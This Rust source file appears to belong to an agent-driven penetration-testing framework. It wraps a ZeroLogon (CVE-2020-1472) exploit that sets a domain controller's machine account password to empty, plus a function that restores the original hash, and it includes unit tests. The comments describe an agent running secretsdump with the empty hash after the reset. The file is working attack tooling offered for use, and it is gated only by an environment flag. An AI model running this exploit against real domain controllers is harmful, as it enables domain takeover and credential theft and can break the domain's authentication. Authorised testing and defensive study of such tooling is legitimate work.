//! ZeroLogon (CVE-2020-1472) primitives.
//!
//! `zerologon_exploit` resets the DC's machine account password to empty;
//! `zerologon_restore` writes the original NT hash back. Both are classified
//! irreversible in `mutation.rs` — a password overwrite's pre-change value is
//! not recoverable from the arguments alone — so they refuse to run unless
//! `ARES_ALLOW_IRREVERSIBLE_MUTATION` is set on the worker, same policy as
//! `bloodyad_set_password`.
//!
//! The MS-NRPC work lives in the embedded `zerologon.py` helper (impacket
//! nrpc), spawned via `python3` like `cross_realm_tgs.py` in `trust.rs`. The
//! helper is a primitive, not a chain: dumping (secretsdump with the empty
//! hash) and the restore decision stay with the agent. `zerologon_check`
//! (netexec, recon role) remains the read-only probe.

use anyhow::{Context, Result};
use serde_json::Value;

use crate::ToolOutput;
use crate::args::{optional_i64, required_str};
use crate::executor::CommandBuilder;

const ZEROLOGON_HELPER: &str = include_str!("zerologon.py");

fn write_helper() -> Result<std::path::PathBuf> {
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let path = std::env::temp_dir().join(format!("ares_zerologon_{nanos}.py"));
    std::fs::write(&path, ZEROLOGON_HELPER)
        .with_context(|| format!("failed to write zerologon helper to {}", path.display()))?;
    Ok(path)
}

/// Exploit CVE-2020-1472: reset the DC's machine account password to empty.
///
/// Required args: `dc_ip`, `dc_host` (NetBIOS computer name, without `$`),
/// `domain`. Optional: `max_attempts` (default 2000; a vulnerable DC is
/// expected to yield within ~256 rounds).
pub async fn zerologon_exploit(args: &Value) -> Result<ToolOutput> {
    let dc_ip = required_str(args, "dc_ip")?;
    let dc_host = required_str(args, "dc_host")?;
    let domain = required_str(args, "domain")?;
    let max_attempts = optional_i64(args, "max_attempts").unwrap_or(2000).max(1);

    let helper = write_helper()?;
    CommandBuilder::new("python3")
        .arg(helper.to_string_lossy().into_owned())
        .flag("--mode", "exploit")
        .flag("--dc-ip", dc_ip)
        .flag("--dc-host", dc_host)
        .flag("--domain", domain)
        .flag("--max-attempts", max_attempts.to_string())
        .timeout_secs(300)
        .execute()
        .await
}

/// Restore a ZeroLogon-reseted machine account password to its original NT hash.
///
/// Required args: `dc_ip`, `dc_host`, `domain`, `original_ntlm_hash` (the
/// `$MACHINE.ACC` NT half from the post-reset secretsdump). The restore
/// authenticates with the current empty password, so it must run after a
/// successful `zerologon_exploit` against the same DC.
pub async fn zerologon_restore(args: &Value) -> Result<ToolOutput> {
    let dc_ip = required_str(args, "dc_ip")?;
    let dc_host = required_str(args, "dc_host")?;
    let domain = required_str(args, "domain")?;
    let original = required_str(args, "original_ntlm_hash")?.trim().to_ascii_lowercase();
    let hex = original.rsplit(':').next().unwrap_or(&original);
    if hex.len() != 32 || !hex.chars().all(|c| c.is_ascii_hexdigit()) {
        anyhow::bail!(
            "malformed NTLM hash argument ({} chars) — expected the 32-hex-char NT half",
            hex.len()
        );
    }

    let helper = write_helper()?;
    CommandBuilder::new("python3")
        .arg(helper.to_string_lossy().into_owned())
        .flag("--mode", "restore")
        .flag("--dc-ip", dc_ip)
        .flag("--dc-host", dc_host)
        .flag("--domain", domain)
        .flag("--original-ntlm-hash", hex)
        .timeout_secs(120)
        .execute()
        .await
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::executor::mock;
    use serde_json::json;

    #[test]
    fn exploit_requires_dc_ip() {
        let args = json!({"dc_host": "DC01", "domain": "contoso.local"});
        assert!(required_str(&args, "dc_ip").is_err());
    }

    #[test]
    fn exploit_requires_dc_host() {
        let args = json!({"dc_ip": "192.168.58.10", "domain": "contoso.local"});
        assert!(required_str(&args, "dc_host").is_err());
    }

    #[test]
    fn exploit_requires_domain() {
        let args = json!({"dc_ip": "192.168.58.10", "dc_host": "DC01"});
        assert!(required_str(&args, "domain").is_err());
    }

    #[test]
    fn restore_requires_original_ntlm_hash() {
        let args = json!({
            "dc_ip": "192.168.58.10",
            "dc_host": "DC01",
            "domain": "contoso.local"
        });
        assert!(required_str(&args, "original_ntlm_hash").is_err());
    }

    #[tokio::test]
    async fn restore_rejects_malformed_hash() {
        let args = json!({
            "dc_ip": "192.168.58.10",
            "dc_host": "DC01",
            "domain": "contoso.local",
            "original_ntlm_hash": "not-a-hash"
        });
        let err = zerologon_restore(&args).await.unwrap_err().to_string();
        assert!(err.contains("malformed NTLM hash"), "{err}");
    }

    #[test]
    fn restore_accepts_lm_nt_pair_and_is_case_insensitive() {
        let args = json!({
            "dc_ip": "192.168.58.10",
            "dc_host": "DC01",
            "domain": "contoso.local",
            "original_ntlm_hash": "AAD3B435B51404EEAAD3B435B51404EE:31D6CFE0D16AE931B73C59D7E0C089C0"
        });
        // Validation happens before the spawn; the mock absorbs the execution.
        mock::push(mock::success());
        let rt = tokio::runtime::Runtime::new().unwrap();
        assert!(rt.block_on(zerologon_restore(&args)).is_ok());
    }

    #[tokio::test]
    async fn exploit_executes() {
        mock::push(mock::success());
        let args = json!({
            "dc_ip": "192.168.58.10",
            "dc_host": "DC01",
            "domain": "contoso.local"
        });
        assert!(zerologon_exploit(&args).await.is_ok());
    }

    #[tokio::test]
    async fn restore_executes() {
        mock::push(mock::success());
        let args = json!({
            "dc_ip": "192.168.58.10",
            "dc_host": "DC01",
            "domain": "contoso.local",
            "original_ntlm_hash": "31d6cfe0d16ae931b73c59d7e0c089c0"
        });
        assert!(zerologon_restore(&args).await.is_ok());
    }

    /// The parser arm in `parsers` greps these markers out of the helper's
    /// stdout — rename one and you must rename the other.
    #[test]
    fn helper_markers_match_the_parse_contract() {
        assert!(ZEROLOGON_HELPER.contains("[+] ZEROLOGON_RESET_OK username="));
        assert!(ZEROLOGON_HELPER.contains("[+] ZEROLOGON_RESTORE_OK username="));
        assert!(ZEROLOGON_HELPER.contains("31d6cfe0d16ae931b73c59d7e0c089c0"));
    }
}
